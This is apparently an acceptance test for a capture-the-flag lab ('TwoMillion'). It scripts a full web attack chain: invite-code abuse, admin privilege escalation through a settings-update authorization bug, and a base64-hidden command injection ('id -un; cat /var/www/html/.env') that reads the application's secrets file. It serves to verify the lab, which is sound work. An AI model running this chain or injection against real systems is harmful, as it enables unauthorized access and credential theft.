#!/usr/bin/env python3
from __future__ import annotations

import base64
import codecs
import json
import os
from pathlib import Path
import secrets

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

ROOT = Path(__file__).resolve().parents[3]
FLAGS = json.loads((ROOT / "labs/twomillion/flags/releases/1.0.0.json").read_text(encoding="utf-8"))["flags"]
BASE = os.environ.get("TWOMILLION_TARGET", "http://twomillion-target").rstrip("/")
session = requests.Session()
session.headers.update({"Host": "2million.trytopwn.test"})


def check(condition: bool, message: str) -> None:
    if not condition:
        raise AssertionError(message)
    print("[PASS] " + message, flush=True)


def call(method: str, path: str, **kwargs) -> requests.Response:
    kwargs.setdefault("timeout", 20)
    kwargs.setdefault("verify", False)
    kwargs.setdefault("allow_redirects", False)
    return session.request(method, BASE + path, **kwargs)


def main() -> None:
    landing = call("GET", "/")
    check(landing.status_code == 200 and "Hack The Box" in landing.text,
          "Captured public landing page is served")

    env_http = call("GET", "/.env")
    check(env_http.status_code == 404 and FLAGS["web"] not in env_http.text,
          "Application configuration is not directly downloadable over HTTP")

    invite_page = call("GET", "/invite")
    check(invite_page.status_code == 200 and "inviteapi.min.js" in invite_page.text,
          "Invite page loads the captured invite API script")

    how = call("POST", "/api/v1/invite/how/to/generate").json()
    check(how.get("success") == 1 and how["data"]["enctype"] == "ROT13",
          "Invite API returns the observed ROT13 instruction")
    instruction = codecs.decode(how["data"]["data"], "rot_13")
    check("/api/v1/invite/generate" in instruction,
          "ROT13 instruction identifies the invite generation route")

    generated = call("POST", "/api/v1/invite/generate").json()
    invite_code = base64.b64decode(generated["data"]["code"]).decode("ascii")
    check(len(invite_code) == 23 and invite_code.count("-") == 3,
          "Invite code is base64-encoded in the API response")

    verified = call("POST", "/api/v1/invite/verify", data={"code": invite_code}).json()
    check(verified.get("success") == 1 and verified["data"]["message"] == "Invite code is valid!",
          "Form-encoded invite verification accepts the decoded code")

    suffix = secrets.token_hex(4)
    username = "ci_" + suffix
    email = username + "@example.test"
    password = "TTP-TwoMillion-CI!2026"
    registered = call(
        "POST",
        "/api/v1/user/register",
        data={
            "code": invite_code,
            "username": username,
            "email": email,
            "password": password,
            "password_confirmation": password,
        },
    )
    check(registered.status_code == 302 and registered.headers.get("Location", "").startswith("/login"),
          "Invite-backed registration creates a normal account")

    api_unauth = call("GET", "/api")
    routes_unauth = call("GET", "/api/v1")
    check(api_unauth.status_code == 401 and routes_unauth.status_code == 401,
          "API version and route discovery require an authenticated session")

    login = call("POST", "/api/v1/user/login", data={"email": email, "password": password})
    check(login.status_code == 302 and login.headers.get("Location") == "/home",
          "Email-based login creates an authenticated session")

    api_version = call("GET", "/api").json()
    api_routes = call("GET", "/api/v1").json()
    check(api_version.get("msg") == "UHC API Version 1.0",
          "Authenticated API version endpoint returns the expected version")
    check("/api/v1/admin/vpn/generate" in api_routes["v1"]["admin"]["POST"],
          "Authenticated API route map discloses the administrator endpoints")

    dashboard = call("GET", "/home")
    access = call("GET", "/home/access")
    check(dashboard.status_code == 200 and "Dashboard" in dashboard.text,
          "Authenticated dashboard is available")
    check(access.status_code == 200 and "/api/v1/user/vpn/generate" in access.text,
          "Access page exposes the VPN connection-pack routes")

    check(username in dashboard.text and "Control Panel: " + username in dashboard.text,
          "Dashboard renders the authenticated account name")
    check("openvpn " + username + ".ovpn" in access.text,
          "Access page renders the account-specific connection-pack filename")

    rules = call("GET", "/home/rules")
    changelog = call("GET", "/home/changelog")
    check(rules.status_code == 200 and "Rules" in rules.text,
          "Rules page is available to authenticated users")
    check(changelog.status_code == 200 and "Changelog" in changelog.text,
          "Change Log page is available to authenticated users")

    auth = call("GET", "/api/v1/user/auth").json()
    check(auth.get("loggedin") is True and auth.get("is_admin") == 0,
          "New account starts as an ordinary authenticated user")

    admin_before = call("GET", "/api/v1/admin/auth").json()
    check(admin_before.get("message") is False,
          "Admin status endpoint reports false for the new account")

    promoted = call(
        "PUT",
        "/api/v1/admin/settings/update",
        json={"email": email, "is_admin": 1},
    )
    if promoted.status_code != 200 or promoted.json().get("status") != "success":
        print("Admin settings response:", promoted.status_code, promoted.text, flush=True)
    check(promoted.status_code == 200 and promoted.json().get("status") == "success",
          "JSON settings update reproduces the original authorization type bug")

    admin_after = call("GET", "/api/v1/admin/auth").json()
    check(admin_after.get("message") is True,
          "Database role update is visible to the admin status endpoint")

    stale_session = call(
        "POST",
        "/api/v1/admin/vpn/generate",
        json={"username": "ordinary-user"},
    )
    check(stale_session.status_code == 401,
          "Existing session does not silently refresh its cached admin role")

    call("GET", "/logout")
    relogin = call("POST", "/api/v1/user/login", data={"email": email, "password": password})
    check(relogin.status_code == 302 and relogin.headers.get("Location") == "/home",
          "Re-login refreshes the session role from the database")

    vpn = call("GET", "/api/v1/user/vpn/generate")
    check(vpn.status_code == 200 and "BEGIN CERTIFICATE" in vpn.text and "BEGIN PRIVATE KEY" in vpn.text,
          "Authenticated VPN route returns a generated connection pack")

    admin_vpn = call(
        "POST",
        "/api/v1/admin/vpn/generate",
        json={"username": "ci_" + suffix},
    )
    check(
        admin_vpn.status_code == 200
        and "BEGIN CERTIFICATE" in admin_vpn.text
        and "BEGIN PRIVATE KEY" in admin_vpn.text,
        "Admin VPN route returns the generated profile for a named account",
    )

    injected_username = base64.b64decode("Y2k7IGlkIC11bjsgY2F0IC92YXIvd3d3L2h0bWwvLmVudiAj").decode("ascii")
    injected = call(
        "POST",
        "/api/v1/admin/vpn/generate",
        json={"username": injected_username},
    )
    check(
        injected.status_code == 200
        and "www-data" in injected.text
        and FLAGS["web"] in injected.text,
        "Admin VPN command injection executes as www-data and returns the exact Web Flag",
    )

    print("TwoMillion full Web attack-chain acceptance: PASS", flush=True)


if __name__ == "__main__":
    main()
